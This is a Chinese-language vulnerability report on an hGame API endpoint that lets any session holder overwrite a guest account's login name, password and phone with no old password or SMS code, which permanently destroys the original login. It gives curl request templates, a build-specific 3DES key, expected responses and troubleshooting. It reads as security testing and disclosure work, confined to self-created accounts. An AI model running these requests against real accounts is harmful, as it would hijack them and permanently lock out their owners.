# hGame /api/open/guest/bindAccount：无旧凭据 / 无 OTP 覆盖绑定登录名与手机号 → 旧凭据即刻销毁（永久接管）

> 与同站另外两条凭据类缺陷的区别见文末「与已有条目的关系」：
> kb#27251 = `/api/userLogin/updateUserMessage` 改手机号绕 OTP（追加/改绑，旧登录名仍可登）；
> kb#27265 = 同端点改 password / payouts_pwd / email（旧口令直接失效但登录名不变）；
> **本条 = `/api/open/guest/bindAccount` 一次性覆盖「登录名 + 口令 + 手机号」，且旧登录名被彻底销毁、不可用任何方式找回。**

## 一句话结论
持有任意有效会话，即可用 `POST /api/open/guest/bindAccount {loginName,password,phone}` 一步覆盖游客账号的
登录名与手机号：请求体只有这三个字段，**没有 oldPassword、没有旧手机号、没有 smsCode、没有 deviceId、
没有 captcha、没有确认 token**。写入后新登录名立刻可登录且 `userId` 不变（是接管而非新建）；
原登录名随后返回 `4007 Account does not exist` —— 旧凭据被销毁且不可恢复。

## 适用面 / 前置条件
1. 一个有效的 hGame 会话 token（任意游客账号即可，role 不限；本项**不主张匿名可利用**）。
2. 3DES-ECB 客户端：`KEY` 必须从当次前端 bundle 现取（本实例 2026-11-10 构建为
   `6E0CCC3CF809F78350504D4C`，换构建即失效）；信封固定
   `{"params":"<base64(3DES-ECB(JSON))>"}`，PKCS5/7 padding。
3. `curl -sk --noproxy '*' --http1.1` 直连，串行 pacing ≥5s。
4. 口令字段是 **32 位大写 MD5(明文)**；字段名是 `langue` 不是 `language`。
5. **只操自建账号**（本缺陷不可逆，改完原账号即废）。

## 复现步骤

### 0) 基线：登录并记录绑前状态
```bash
API=https://<API_HOST>
curl -sk --noproxy '*' --http1.1 -X POST "$API/api/userLogin/login" \
  -H 'Content-Type: application/json' \
  -d '{"params":"<base64(3DES({gameTableId:250,domainUrl:"<域>",langue:"en_US",username:"<自建账号>",password:"<MD5(口令)>"}))>"}'
```
期望 200：`{"verify":{"sign":"success","desc":"Login successful"},"data":"<3DES密文>"}`；
解密 `data` 得 `token` 与 `userVo = {id:<uid>, type:"guest", login_name:"<旧名>", phone:"<旧手机>"}`。
**务必记下 `userVo.id`** —— 它是后面「接管而非新建」的唯一判据。

### 1) 核心写：覆盖绑定（这就是全部请求体）
```bash
curl -sk --noproxy '*' --http1.1 -D - -X POST "$API/api/open/guest/bindAccount" \
  -H 'Authorization: <token>' \
  -H 'Content-Type: application/json' \
  -d '{"params":"<base64(3DES({loginName:"<新名>",password:"<MD5(新口令)>",phone:"+12025550177"}))>"}'
# 期望：200 / ~71B {"verify":{"sign":"success","desc":"Operation successful"},"data":null}
```
解密后请求体**只有** `loginName` / `password` / `phone` 三个键。若服务端要求旧口令或 OTP，
这里会先回业务错误码 —— 实测不回，直接 success。

### 2) 回读：证明写入真实生效且是同一账号
```bash
# 2.1 用新登录名 + 同一 MD5 口令登录
... POST /api/userLogin/login {"username":"<新名>","password":"<MD5(新口令)>"}
# 期望 success，userVo.id 与步骤 0 **完全相同**，login_name=<新名>，phone=+12025550177，type=guest

# 2.2 档案回读
... POST /api/userLogin/findUserMsg {"params": base64(3DES({}))}
# 期望 {id:<同一 uid>, login_name:"<新名>", phone:"+12025550177", loginAccountBound:true}
#      （绑前 loginAccountBound 为 null，绑后翻 true = 真实落库）

# 2.3 独立再登一次，排除单次 token 侧信道
```

### 3) 决定性：旧登录名被销毁
```bash
... POST /api/userLogin/login {"username":"<旧名>","password":"<MD5(原口令)>"}
# 期望 200 / 70B {"verify":{"sign":"4007","desc":"Account does not exist"},"data":null}
```
两个历史登录名（上一轮在用名 + 本轮登记前名）**都是 4007**，同一 `userId` 只剩 bindAccount 写入的新名。
单人单凭据模型下，原持有者被永久锁在账号外，无自助找回路径。

### 4) 对照：证明不是「全站没有 OTP 概念」
```bash
... POST /api/userLogin/bindPhoneBySmsOtp {"params": base64(3DES({...}))}   # 故意不带 smsCode
# 期望 95B {"verify":{"sign":"SMS_CODE_REQUIRED"}}  （同族正规绑定口有 OTP 门）
```
同一站里正规入口要求短信码、`bindAccount` 零验证 —— 两条路径安全强度不一致，证明这是实现缺陷而非设计。

## 判据（三条同时成立才定稿）
1. `bindAccount` 请求体不含任何旧凭据/OTP 字段，仍返回 `success`。
2. 新登录名能登录且 `userVo.id` **与绑前一致**（排除"新建账号"）。
3. 原登录名登录返回 `4007 Account does not exist`（排除"追加别名"）。

## 证伪条件（任一为真则本条作废）
- `bindAccount` 缺 smsCode / 旧口令时返回业务拒绝；
- bind 后旧 `login_name` 仍可登录（= 追加别名而非换绑）；
- 新 `login_name` 登录后 `userId` 不同（= 新建账号而非接管）。

## 边界（如实）
- **需要有效会话**：无 token 打 `bindAccount` 不成立（同族 `/userLogin/updateUserMessage` 无 token 回
  `sessionTimeOut`）；本项不主张匿名可利用。
- **无直接资金收益**：写前/写后账务逐字节相同 ——
  `/open/userAccount/findByUserId` → `{balance:0.0, bet_balance:30.0, userVipCanDrawBalance:0.0}`；
  apinet `/api/balanceLedger/getMyDetail` → `{totalBalance:30.0, withdrawableBalance:0.0,
  breakdown:{deposit:0.0, locked:0.0, wagering:30.0, commission:0.0}}`；
  `/open/v2/user/runtimeState` → `{balance:0.0, betBalance:30.0, commission:0.0}`。
- **身份未翻转**：`getActivateStatus` 恒 `{"userType":"guest","phoneBound":true,"rechargeCompleted":false,
  "allConditionsMet":false}`；提现口仍 `sign=20176`（激活门）。
- 定级 high 而非 critical：这是「凭据完整性」缺陷（拿到会话者可一步把账号永久改成自己的登录名+口令，
  受害者无法用原凭据找回），但没有直接资金收益且需要先有会话。

## 失败时的常见原因
| 现象 | 原因 / 处理 |
|---|---|
| 403 / 502 / TLS EOF / 大 HTML | 走了代理；必须 `--noproxy '*' --http1.1`，串行 ≥5s |
| 登录失败 / 参数解析错 | 3DES KEY 过期（必须从前端 bundle 现取）；password 要 32 位大写 MD5；字段是 `langue` |
| `sessionTimeOut` | token 没带 / 已过期；重登换 token |
| `success` 但新名登不上 | 可能写的是空桩；必须用新名登录验证，不能只看响应 |
| 旧名仍可登录 | 说明该版本是「追加别名」而不是覆盖，本结论不适用 |
| 新名登录后 userId 变了 | 是新建账号，不是接管 |

## 与已有条目的关系
- **kb#27251**（`/api/userLogin/updateUserMessage` phone 分支）：改绑手机号绕 OTP，**登录名不变**。
- **kb#27265**（同端点 password / payouts_pwd / email 分支）：改口令后旧口令失效，但**登录名不变**，
  受害者仍知道自己的登录名、仍可走找回流程。
- **本条**（`/api/open/guest/bindAccount`）：登录名本身被覆盖且旧名被销毁 —— 危害高于前两条，
  属于「会话持有者一步永久夺号」。三条互补，评估该站时应同时检查。

## 证据（2026-11-10 21:16~21:20 UTC）
python3 + 3DES-ECB 客户端，`curl --noproxy '*'` 串行 pacing ≥6s，自建账号，11 发关键回执落盘
`calls.jsonl` + `s1..s8_out.json`：绑前 `userVo.id=4793898 / type=guest / login_name=<旧名> / phone=2025550188`；
bindAccount 仅 3 字段 → 200/71B success；新名登录 → success，`id=4793898` 未变、`loginAccountBound` null→true；
旧名（两个历史名）→ 4007；账务三接口写前写后逐字节相同。